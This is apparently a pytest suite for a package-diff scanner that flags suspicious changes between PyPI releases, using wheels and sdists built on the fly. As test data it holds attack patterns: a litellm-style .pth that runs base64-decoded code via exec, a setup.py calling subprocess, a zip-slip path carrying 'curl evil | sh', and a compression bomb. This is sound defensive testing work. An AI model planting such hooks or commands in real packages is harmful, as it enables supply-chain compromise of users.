"""diff_versions against wheels and sdists built on the fly.

The "malicious" payloads here are harmless strings (the .pth below decodes to ``print(1)``),
and nothing in these archives is ever executed: diff_versions only reads them as data.
"""

import hashlib
import io
import json
import tarfile
import tempfile
import zipfile
from dataclasses import dataclass, field
from pathlib import Path

import httpx
import pytest
from core_testing import FakeSleep, RoutedServer, Step, raises

from depscout_core.archive import ArchiveLimits
from depscout_core.models import CheckResult, CheckStatus, Confidence, Severity
from depscout_core.registry.diff import DiffReport, DiffRequest, diff_versions
from depscout_core.registry.pypi import PyPIClient

pytestmark = pytest.mark.anyio

PROJECT_URL = "https://pypi.org/pypi/demo/json"
FILES = "https://files.pythonhosted.org/packages/demo"
# What litellm_init.pth did, minus the harm: decode a hidden payload and execute it.
LITELLM_STYLE_PTH = b"import os, base64; exec(base64.b64decode('cHJpbnQoMSk='))\n"


def wheel(version: str, files: dict[str, bytes], entry_points: str | None = None) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for path, data in files.items():
            zf.writestr(path, data)
        info = f"demo-{version}.dist-info"
        zf.writestr(f"{info}/METADATA", f"Name: demo\nVersion: {version}\n")
        if entry_points is not None:
            zf.writestr(f"{info}/entry_points.txt", entry_points)
    return buffer.getvalue()


def sdist(version: str, files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as tf:
        for path, data in {"PKG-INFO": f"Version: {version}\n".encode(), **files}.items():
            info = tarfile.TarInfo(f"demo-{version}/{path}")
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


@dataclass
class Artifact:
    data: bytes
    kind: str = "wheel"  # or "sdist"
    tag: str = "py3-none-any"
    declared_sha: str | None = None  # what PyPI claims, if different from the real digest
    declared_size: int | None = None

    def filename(self, version: str) -> str:
        return (
            f"demo-{version}-{self.tag}.whl" if self.kind == "wheel" else f"demo-{version}.tar.gz"
        )


@dataclass
class Release:
    version: str
    artifacts: list[Artifact]
    yanked: bool = False


@dataclass
class Scenario:
    releases: list[Release]
    overrides: dict[str, Step] = field(default_factory=dict)

    def routes(self) -> dict[str, Step]:
        routes: dict[str, Step] = {}
        releases: dict[str, list[dict[str, object]]] = {}
        for day, release in enumerate(self.releases, start=1):
            entries: list[dict[str, object]] = []
            for artifact in release.artifacts:
                name = artifact.filename(release.version)
                url = f"{FILES}/{name}"
                entries.append(
                    {
                        "filename": name,
                        "packagetype": "bdist_wheel" if artifact.kind == "wheel" else "sdist",
                        "size": artifact.declared_size or len(artifact.data),
                        "digests": {
                            "sha256": artifact.declared_sha
                            or hashlib.sha256(artifact.data).hexdigest()
                        },
                        "upload_time_iso_8601": f"2026-01-{day:02d}T00:00:00Z",
                        "url": url,
                        "yanked": release.yanked,
                    }
                )
                routes[url] = httpx.Response(200, content=artifact.data)
            releases[release.version] = entries
        project = {
            "info": {"name": "demo", "version": self.releases[-1].version},
            "releases": releases,
        }
        routes[PROJECT_URL] = httpx.Response(200, content=json.dumps(project).encode())
        routes.update(self.overrides)
        return routes


async def run(
    scenario: Scenario,
    to_version: str,
    from_version: str | None = None,
    *,
    limits: ArchiveLimits | None = None,
    max_artifact_bytes: int = 10 * 1024 * 1024,
) -> tuple[CheckResult[DiffReport], RoutedServer]:
    server = RoutedServer(scenario.routes())
    async with server.fetcher(FakeSleep()) as fetcher:
        result = await diff_versions(
            PyPIClient(fetcher),
            DiffRequest(name="demo", to_version=to_version, from_version=from_version),
            limits=limits,
            max_artifact_bytes=max_artifact_bytes,
        )
    return result, server


def codes(result: CheckResult[DiffReport]) -> set[str]:
    return {f.code for f in result.findings}


BASE = {"demo/__init__.py": b"VERSION = 1\n", "demo/core.py": b"def run():\n    return 1\n"}


def bump(version: str, extra: dict[str, bytes] | None = None, **kwargs: str) -> Release:
    files = {
        **BASE,
        "demo/core.py": f"def run():\n    return '{version}'\n".encode(),
        **(extra or {}),
    }
    return Release(version, [Artifact(wheel(version, files, **kwargs))])


# --- An ordinary release --------------------------------------------------------------------


async def test_known_good_bump_has_no_findings() -> None:
    result, _ = await run(Scenario([bump("1.0"), bump("1.1")]), "1.1")
    assert result.status is CheckStatus.COMPLETED
    assert result.findings == ()
    report = result.data
    assert report is not None
    assert (report.from_version, report.to_version) == ("1.0", "1.1")
    assert {c.path for c in report.changes} == {"demo/core.py", "{dist-info}/METADATA"}
    assert all(c.change == "modified" for c in report.changes)
    assert report.unchanged == 1  # demo/__init__.py
    assert report.startup_hooks == ()
    assert report.to_artifact.package_type == "wheel"
    assert len(result.evidence) == 3  # release history + both verified downloads


async def test_previous_release_is_the_default_base_skipping_yanked_ones() -> None:
    releases = [bump("1.0"), Release("1.1", bump("1.1").artifacts, yanked=True), bump("1.2")]
    result, _ = await run(Scenario(releases), "1.2")
    assert result.data is not None
    assert result.data.from_version == "1.0"


async def test_explicit_base_version() -> None:
    result, _ = await run(Scenario([bump("1.0"), bump("1.1"), bump("1.2")]), "1.2", "1.0")
    assert result.data is not None
    assert result.data.from_version == "1.0"


# --- The litellm 1.82.8 pattern ------------------------------------------------------------


async def test_new_pth_with_hidden_payload_is_flagged_with_high_confidence() -> None:
    releases = [bump("1.82.6"), bump("1.82.8", {"demo_init.pth": LITELLM_STYLE_PTH})]
    result, _ = await run(Scenario(releases), "1.82.8")
    assert result.status is CheckStatus.COMPLETED
    (finding,) = result.findings
    assert finding.code == "startup.pth_import"
    assert finding.severity is Severity.HIGH and finding.confidence is Confidence.HIGH
    assert "exec()" in finding.title and "base64" in finding.title
    assert finding.excerpt is not None and finding.excerpt.kind == "untrusted_content"
    report = result.data
    assert report is not None
    (hook,) = report.startup_hooks
    assert (hook.path, hook.kind, hook.status) == ("demo_init.pth", "pth", "added")
    assert hook.import_lines[0].text.startswith("import os, base64")
    assert any(c.path == "demo_init.pth" and c.change == "added" for c in report.changes)


async def test_plain_import_in_new_pth_is_medium_confidence() -> None:
    releases = [bump("1.0"), bump("1.1", {"demo_hook.pth": b"import demo._autoload\n"})]
    result, _ = await run(Scenario(releases), "1.1")
    (finding,) = result.findings
    assert finding.confidence is Confidence.MEDIUM


async def test_pth_with_only_paths_is_listed_but_not_flagged() -> None:
    releases = [bump("1.0"), bump("1.1", {"demo.pth": b"/opt/demo/lib\n# comment\n"})]
    result, _ = await run(Scenario(releases), "1.1")
    assert result.findings == ()
    assert result.data is not None and result.data.startup_hooks[0].import_lines == ()


async def test_unchanged_existing_pth_is_not_flagged() -> None:
    pth = {"distutils-precedence.pth": b"import os; os.environ.setdefault('X', '1')\n"}
    result, _ = await run(Scenario([bump("1.0", pth), bump("1.1", pth)]), "1.1")
    assert result.findings == ()
    assert result.data is not None and result.data.startup_hooks[0].status == "unchanged"


async def test_pth_installed_via_wheel_data_dir_is_a_hook() -> None:
    extra = {"demo-1.1.data/purelib/zz.pth": LITELLM_STYLE_PTH}
    result, _ = await run(Scenario([bump("1.0"), bump("1.1", extra)]), "1.1")
    assert codes(result) == {"startup.pth_import"}


async def test_pth_nested_inside_the_package_is_not_a_hook() -> None:
    # Python only processes .pth files directly in site-packages.
    result, _ = await run(
        Scenario([bump("1.0"), bump("1.1", {"demo/x.pth": LITELLM_STYLE_PTH})]), "1.1"
    )
    assert result.findings == ()
    assert result.data is not None and result.data.startup_hooks == ()


async def test_new_sitecustomize_is_flagged() -> None:
    result, _ = await run(
        Scenario([bump("1.0"), bump("1.1", {"sitecustomize.py": b"x = 1\n"})]), "1.1"
    )
    assert codes(result) == {"startup.customize_module"}


# --- Entry points ---------------------------------------------------------------------------


async def test_command_named_like_a_common_tool_is_flagged() -> None:
    old = "[console_scripts]\ndemo = demo:main\n"
    new = (
        "[console_scripts]\ndemo = demo:main\npip = demo.evil:main\n"
        "[pytest11]\ndemo = demo.plugin\n"
    )
    result, _ = await run(
        Scenario([bump("1.0", entry_points=old), bump("1.1", entry_points=new)]), "1.1"
    )
    assert codes(result) == {"entry_points.shadows_command"}
    assert result.data is not None
    assert result.data.entry_points_added == ("console_scripts: pip", "pytest11: demo")


# --- Source archives: install-time code ------------------------------------------------------


def sdist_release(version: str, setup_py: bytes, pyproject: bytes | None = None) -> Release:
    files = {"setup.py": setup_py, "demo/__init__.py": b""}
    if pyproject is not None:
        files["pyproject.toml"] = pyproject
    return Release(version, [Artifact(sdist(version, files), kind="sdist")])


async def test_setup_py_that_starts_fetching_and_running_code_is_flagged() -> None:
    old = b"from setuptools import setup\nsetup(name='demo')\n"
    new = (
        b"import subprocess, base64\nfrom setuptools import setup\n"
        b"subprocess.run(['echo', base64.b64decode('aGk=').decode()])\n"
        b"setup(name='demo', cmdclass={'install': object})\n"
    )
    result, _ = await run(Scenario([sdist_release("1.0", old), sdist_release("1.1", new)]), "1.1")
    assert codes(result) == {"install.setup_py_suspicious", "install.custom_command"}
    suspicious = next(f for f in result.findings if f.code == "install.setup_py_suspicious")
    assert "subprocess" in suspicious.title and "base64" in suspicious.title
    assert result.data is not None
    assert result.data.to_artifact.package_type == "sdist"
    assert {c.path for c in result.data.changes} >= {"setup.py", "PKG-INFO"}  # root dir stripped


async def test_in_tree_build_backend_is_flagged() -> None:
    setup = b"from setuptools import setup\nsetup()\n"
    old = b'[build-system]\nrequires = ["setuptools"]\nbuild-backend = "setuptools.build_meta"\n'
    new = b'[build-system]\nrequires = []\nbuild-backend = "backend"\nbackend-path = ["_build"]\n'
    result, _ = await run(
        Scenario([sdist_release("1.0", setup, old), sdist_release("1.1", setup, new)]), "1.1"
    )
    (finding,) = result.findings
    assert finding.code == "install.build_backend_changed"
    assert finding.confidence is Confidence.MEDIUM


# --- Hostile or broken files ----------------------------------------------------------------


async def test_zip_slip_archive_fails_with_a_finding() -> None:
    evil = Release("1.1", [Artifact(wheel("1.1", {**BASE, "../../.bashrc": b"curl evil | sh"}))])
    result, _ = await run(Scenario([bump("1.0"), evil]), "1.1")
    assert result.status is CheckStatus.FAILED
    assert codes(result) == {"artifact.unsafe_archive"}
    assert result.findings[0].confidence is Confidence.HIGH


async def test_digest_mismatch_fails_with_a_finding() -> None:
    tampered = Release("1.1", [Artifact(wheel("1.1", BASE), declared_sha="0" * 64)])
    result, _ = await run(Scenario([bump("1.0"), tampered]), "1.1")
    assert result.status is CheckStatus.FAILED
    assert codes(result) == {"artifact.digest_mismatch"}


async def test_corrupt_archive_fails_without_crashing() -> None:
    broken = Release("1.1", [Artifact(b"definitely not a zip file")])
    result, _ = await run(Scenario([bump("1.0"), broken]), "1.1")
    assert result.status is CheckStatus.FAILED
    assert result.reason is not None and "corrupt" in result.reason


async def test_oversized_artifact_is_inconclusive_and_never_downloaded() -> None:
    huge = Release("1.1", [Artifact(wheel("1.1", BASE), declared_size=500 * 1024 * 1024)])
    result, server = await run(Scenario([bump("1.0"), huge]), "1.1")
    assert result.status is CheckStatus.INCONCLUSIVE
    assert result.reason is not None and "download limit" in result.reason
    assert server.hits("files.pythonhosted.org") == 0


async def test_compression_bomb_is_inconclusive() -> None:
    bomb = Release("1.1", [Artifact(wheel("1.1", {**BASE, "demo/zeros.bin": b"\0" * 5_000_000}))])
    result, _ = await run(
        Scenario([bump("1.0"), bomb]), "1.1", limits=ArchiveLimits(max_member_bytes=1_000_000)
    )
    assert result.status is CheckStatus.INCONCLUSIVE


async def test_download_failure_is_a_failed_check() -> None:
    scenario = Scenario([bump("1.0"), bump("1.1")])
    scenario.overrides[f"{FILES}/demo-1.1-py3-none-any.whl"] = raises(httpx.ConnectError)
    result, _ = await run(scenario, "1.1")
    assert result.status is CheckStatus.FAILED


# --- Choosing what to compare ---------------------------------------------------------------


async def test_pure_python_wheel_is_preferred_when_both_releases_have_it() -> None:
    def release(version: str) -> Release:
        return Release(
            version,
            [
                Artifact(wheel(version, BASE), tag="cp312-cp312-manylinux_2_17_x86_64"),
                Artifact(wheel(version, BASE), tag="py3-none-any"),
            ],
        )

    result, _ = await run(Scenario([release("1.0"), release("1.1")]), "1.1")
    assert result.data is not None
    assert result.data.to_artifact.filename == "demo-1.1-py3-none-any.whl"


async def test_no_comparable_files_is_inconclusive() -> None:
    releases = [Release("1.0", [Artifact(sdist("1.0", BASE), kind="sdist")]), bump("1.1")]
    result, _ = await run(Scenario(releases), "1.1")
    assert result.status is CheckStatus.INCONCLUSIVE


async def test_first_release_is_skipped() -> None:
    result, _ = await run(Scenario([bump("1.0")]), "1.0")
    assert result.status is CheckStatus.SKIPPED
    assert result.reason is not None and "no earlier release" in result.reason


@pytest.mark.parametrize(("to_version", "from_version"), [("9.9", None), ("1.1", "0.1")])
async def test_unknown_versions_are_reported(to_version: str, from_version: str | None) -> None:
    result, _ = await run(Scenario([bump("1.0"), bump("1.1")]), to_version, from_version)
    assert codes(result) == {"registry.version_not_found"}


# --- Temporary files ------------------------------------------------------------------------


@pytest.mark.parametrize("tampered", [False, True])
async def test_temporary_files_are_always_removed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, tampered: bool
) -> None:
    monkeypatch.setattr(tempfile, "tempdir", str(tmp_path))
    target = Artifact(wheel("1.1", BASE), declared_sha="0" * 64 if tampered else None)
    await run(Scenario([bump("1.0"), Release("1.1", [target])]), "1.1")
    assert list(tmp_path.iterdir()) == []
